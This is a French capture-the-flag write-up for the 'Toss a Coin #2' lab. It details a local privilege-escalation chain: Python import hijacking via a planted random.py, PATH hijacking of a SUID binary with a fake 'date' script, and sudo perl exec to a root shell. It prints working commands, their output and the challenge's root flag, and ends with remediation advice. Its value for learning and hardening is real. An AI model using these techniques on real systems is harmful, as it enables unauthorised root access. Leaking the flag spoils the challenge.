# Toss a Coin #2

## Informations

- **Challenge :** Toss a Coin #2
- **Difficulté :** Easy
- **Points :** 955
- **Cible :** `10.10.0.12`
- **Objectif :** récupérer `/root/root.txt`
- **Utilisateur initial :** `jaskier`
- **Utilisateur final :** `root`

---

## 1. Introduction

Le challenge demande de rechercher le fichier `root.txt`.

L'objectif était d'obtenir un shell `root` à partir du compte initial `jaskier`.

La chaîne d'exploitation finale est :

```text
Jaskier
   |
   | sudo autorise Python sur toss-a-coin.py
   | Python import hijacking avec random.py
   v
Yen
   |
   | /home/yen/portal est SUID/SGID root
   | PATH hijacking de la commande "date"
   v
Geralt
   |
   | sudo NOPASSWD autorise /usr/bin/perl
   | Perl permet d'exécuter /bin/bash -p
   v
Root
   |
   +--> /root/root.txt
```

---

# 2. Énumération initiale

Nous étions connecté en SSH avec l'utilisateur `jaskier`.

### Vérification des utilisateurs

```bash
id
```

Résultat :

```text
uid=1001(jaskier) gid=1001(jaskier) groups=1001(jaskier)
uid=1002(yen) gid=1002(yen) groups=1002(yen)
uid=1003(geralt) gid=1003(geralt) groups=1003(geralt)
uid=1000(ciri) gid=1000(ciri) groups=1000(ciri)
```

Les utilisateurs intéressants sont donc `jaskier`, `yen`, `geralt` et `ciri`.

---

# 3. Énumération des répertoires utilisateurs

```bash
ls -la /home
```

Résultat :

```text
total 32
drwxr-xr-x 1 root    root    4096 Aug 27 09:42 .
drwxr-xr-x 1 root    root    4096 Aug 27 09:42 ..
drwxr-x--- 1 ciri    ciri    4096 Aug 27 09:42 ciri
drwxr-x--- 1 geralt  geralt  4096 Aug 27 09:42 geralt
drwxr-xr-x 1 jaskier jaskier 4096 Sep 17 12:14 jaskier
drwxr-x--- 1 yen     yen     4096 Aug 27 09:42 yen
```

Les répertoires de `ciri`, `geralt` et `yen` ne sont pas directement accessibles depuis `jaskier`.

---

# 4. Fichiers de Jaskier

```bash
find /home/jaskier -type f -ls
```

Résultat pertinent :

```text
-r-------- 1 jaskier jaskier   33 Jul 23 13:42 /home/jaskier/user.txt
-rw-r--r-- 1 root    root     1430 Aug 27 09:42 /home/jaskier/toss-a-coin.py
```

Le fichier `toss-a-coin.py` appartient à `root` et n'est pas modifiable par `jaskier`.

---

# 5. Énumération sudo de Jaskier

```bash
sudo -l
```

Résultat :

```text
Matching Defaults entries for jaskier on the_continent:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User jaskier may run the following commands on the_continent:
    (yen) /usr/bin/python3 /home/jaskier/toss-a-coin.py
```

Jaskier peut donc exécuter précisément :

```bash
sudo -u yen /usr/bin/python3 /home/jaskier/toss-a-coin.py
```

Le script est exécuté avec l'identité de `yen`.

---

# 6. Exploitation Python : import hijacking

L'analyse du script a montré qu'il utilise :

```python
import random
```

Nous avons créé le fichier contrôlé par `jaskier` :

```text
/home/jaskier/random.py
```

avec :

```python
import os
os.system("/bin/bash -i")
```

Lors de l'exécution :

```bash
sudo -u yen /usr/bin/python3 /home/jaskier/toss-a-coin.py
```

Python charge alors `/home/jaskier/random.py` à la place du module `random` standard.

Une première tentative avec directement :

```text
/bin/bash -i
```

a provoqué :

```text
SyntaxError: invalid syntax
```

Le payload a donc été corrigé avec `os.system()`.

### Exécution réussie

```bash
sudo -u yen /usr/bin/python3 /home/jaskier/toss-a-coin.py
```

Résultat :

```text
bash: warning: setlocale: LC_ALL: cannot change locale (en_US.UTF-8): No such file or directory
yen@the_continent:/home/jaskier$
```

Vérification :

```bash
id
```

Résultat :

```text
uid=1002(yen) gid=1002(yen) groups=1002(yen)
```

### Technique utilisée

**Python import hijacking / module hijacking**

La vulnérabilité vient du chargement d'un module contrôlé par l'utilisateur avant le module standard attendu.

Chaîne obtenue :

```text
Jaskier -> Yen
```

---

# 7. Énumération depuis Yen

Recherche de fichiers appartenant à `yen` :

```bash
find /home/yen /tmp /opt /var/www -type f -user yen -ls 2>/dev/null
```

Résultat :

```text
-rw-r--r-- 1 yen yen 3526 May  9 11:07 /home/yen/.bashrc
-rw-r--r-- 1 yen yen  807 May  9 11:07 /home/yen/.profile
-rw-r--r-- 1 yen yen  220 May  9 11:07 /home/yen/.bash_logout
```

Recherche de références à `geralt` et `ciri` :

```bash
grep -RilE 'geralt|ciri' /etc /opt /var/www /home 2>/dev/null
```

Résultat pertinent :

```text
/etc/sudoers.d/geralt
/home/jaskier/toss-a-coin.py
/home/yen/portal
```

Le fichier `/home/yen/portal` devient alors une piste importante.

---

# 8. Découverte du portail

```bash
ls -la /home/yen/portal
```

Résultat :

```text
-rwsr-sr-x 1 root root 16872 Aug 27 09:42 /home/yen/portal
```

Les bits `SUID` et `SGID` sont visibles dans :

```text
-rwsr-sr-x
   ^  ^
  SUID SGID
```

Le propriétaire du binaire est `root`.

---

# 9. Analyse statique de `portal`

La commande `file` n'était pas disponible sur la machine.

Nous avons utilisé :

```bash
strings /home/yen/portal
```

Éléments intéressants :

```text
setuid
setgid
system
puts
getchar
```

et :

```text
I am preparing a portal for you Geralt.
/bin/echo -n 'It will be ready in about ' && date --date='next hour' -R
You just have to wait for it
```

Le point important est l'appel à `date` sans chemin absolu.

Le programme utilise donc la résolution de commande via le `PATH`.

---

# 10. PATH hijacking : Yen → Geralt

Le `PATH` initial était :

```text
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Nous avons créé un faux `date` contrôlé par `yen` :

```bash
printf '#!/bin/bash\nid\n' > /home/yen/date
chmod +x /home/yen/date
```

Puis nous avons placé `/home/yen` en première position :

```bash
PATH=/home/yen:$PATH /home/yen/portal
```

Résultat :

```text
I am preparing a portal for you Geralt.
It will be ready in about
uid=1003(geralt) gid=1002(yen) groups=1002(yen)
You just have to wait for it
```

Notre faux `date` était donc exécuté avec :

```text
uid=1003(geralt)
```

Le binaire `portal` change l'UID avant l'appel à `system()`.

---

## 10.1 Obtention du shell Geralt

Le faux `date` a ensuite été remplacé par :

```bash
printf '#!/bin/bash\n/bin/bash -p\n' > /home/yen/date
chmod +x /home/yen/date
```

Puis :

```bash
PATH=/home/yen:$PATH /home/yen/portal
```

Nous avons obtenu :

```text
geralt@the_continent:/home$
```

Vérification :

```bash
id
```

Résultat :

```text
uid=1003(geralt) gid=1002(yen) groups=1002(yen)
```

La chaîne devient :

```text
Jaskier -> Yen -> Geralt
```

---

# 11. Énumération sudo de Geralt

Depuis le shell `geralt` :

```bash
sudo -l
```

Résultat :

```text
Matching Defaults entries for geralt on the_continent:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User geralt may run the following commands on the_continent:
    (root) NOPASSWD: /usr/bin/perl
```

Geralt peut donc exécuter `/usr/bin/perl` en tant que `root`, sans mot de passe.

---

# 12. Geralt → Root

Commande utilisée :

```bash
sudo /usr/bin/perl -e 'exec "/bin/bash -p"'
```

Des avertissements de locale sont apparus :

```text
perl: warning: Setting locale failed.
perl: warning: Please check that your locale settings:
...
bash: warning: setlocale: LC_ALL: cannot change locale (en_US.UTF-8): No such file or directory
```

Ces avertissements n'empêchent pas l'exploitation.

Vérification :

```bash
id
```

Résultat :

```text
uid=0(root) gid=0(root) groups=0(root)
```

Nous sommes maintenant `root`.

---

# 13. Récupération du root.txt

Commande :

```bash
cat /root/root.txt
```

Résultat :

```text
EPI{D3s71Ny_1s_Ju5t_Th3_3mB0D1m3Nt_0f_Th3_S0uL_S_D3s1R3_T0_Gr0W}
```

### Root flag

```text
EPI{D3s71Ny_1s_Ju5t_Th3_3mB0D1m3Nt_0f_Th3_S0uL_S_D3s1R3_T0_Gr0W}
```

---

# 14. Résumé des techniques

| Étape | Technique | Résultat |
|---|---|---|
| Énumération | `id`, `ls`, `find` | Identification des utilisateurs et fichiers |
| Sudo enumeration | `sudo -l` | Jaskier peut exécuter Python en tant que Yen |
| Import hijacking | `random.py` | Exécution de code sous Yen |
| Privilege escalation | `os.system("/bin/bash -i")` | **Jaskier → Yen** |
| Binary enumeration | `strings` | Découverte du fonctionnement de `portal` |
| SUID abuse | `/home/yen/portal` | Binaire exécuté avec privilèges élevés |
| PATH hijacking | faux `date` | Exécution de code sous Geralt |
| Privilege escalation | `/bin/bash -p` | **Yen → Geralt** |
| Sudo enumeration | `sudo -l` | Geralt peut lancer Perl en root |
| Sudo abuse | Perl `exec()` | **Geralt → Root** |
| Flag retrieval | `cat` | Récupération de `/root/root.txt` |

---

# 15. Chaîne d'exploitation complète

```text
                         Jaskier
                            |
                            | sudo
                            | /usr/bin/python3
                            | toss-a-coin.py
                            v
                    import random
                            |
                            | import hijacking
                            v
              /home/jaskier/random.py
                            |
                            | os.system("/bin/bash -i")
                            v
                           Yen
                            |
                            | /home/yen/portal
                            | SUID/SGID root
                            |
                            | system("... date ...")
                            | date sans chemin absolu
                            v
                    faux /home/yen/date
                            |
                            | PATH hijacking
                            v
                         Geralt
                            |
                            | sudo NOPASSWD
                            | /usr/bin/perl
                            v
                          Root
                            |
                            v
                    /root/root.txt
```

---

# 16. Vulnérabilités identifiées

## Python import hijacking

Le script privilégié importe :

```python
import random
```

Un fichier `random.py` contrôlé par l'utilisateur peut être chargé à la place du module attendu.

**Remédiation :**
- éviter l'exécution de scripts privilégiés depuis des répertoires contrôlés par des utilisateurs ;
- contrôler les chemins d'import Python ;
- utiliser un environnement d'exécution maîtrisé.

## PATH hijacking

`portal` utilise :

```text
date --date='next hour' -R
```

au lieu d'un chemin absolu.

**Remédiation :**

Utiliser par exemple :

```text
/usr/bin/date
```

et éviter `system()` lorsque cela n'est pas nécessaire.

## Binaire SUID

Le fichier :

```text
/home/yen/portal
```

est :

```text
-rwsr-sr-x 1 root root
```

Un binaire SUID doit minimiser les interactions avec l'environnement utilisateur, notamment `PATH`, variables d'environnement et commandes externes.

## Permission sudo dangereuse

Geralt dispose de :

```text
(root) NOPASSWD: /usr/bin/perl
```

Perl étant un interpréteur généraliste, cette permission permet l'exécution de commandes arbitraires avec les privilèges root.

**Remédiation :**
limiter les commandes `sudo` aux exécutables strictement nécessaires et éviter d'autoriser des interpréteurs génériques (`perl`, `python`, `ruby`, etc.) en tant que root.

---

# 17. Conclusion

L'exploitation complète repose sur trois vulnérabilités principales :

1. **Python import hijacking** permettant de passer de `jaskier` à `yen`.
2. **PATH hijacking** dans le binaire SUID `portal` permettant de passer de `yen` à `geralt`.
3. **Sudo NOPASSWD sur Perl** permettant de passer de `geralt` à `root`.

La chaîne finale est :

```text
Jaskier → Yen → Geralt → Root
```

Le fichier demandé par le challenge a finalement été récupéré :

```text
/root/root.txt
```

Flag :

```text
EPI{D3s71Ny_1s_Ju5t_Th3_3mB0D1m3Nt_0f_Th3_S0uL_S_D3s1R3_T0_Gr0W}
```
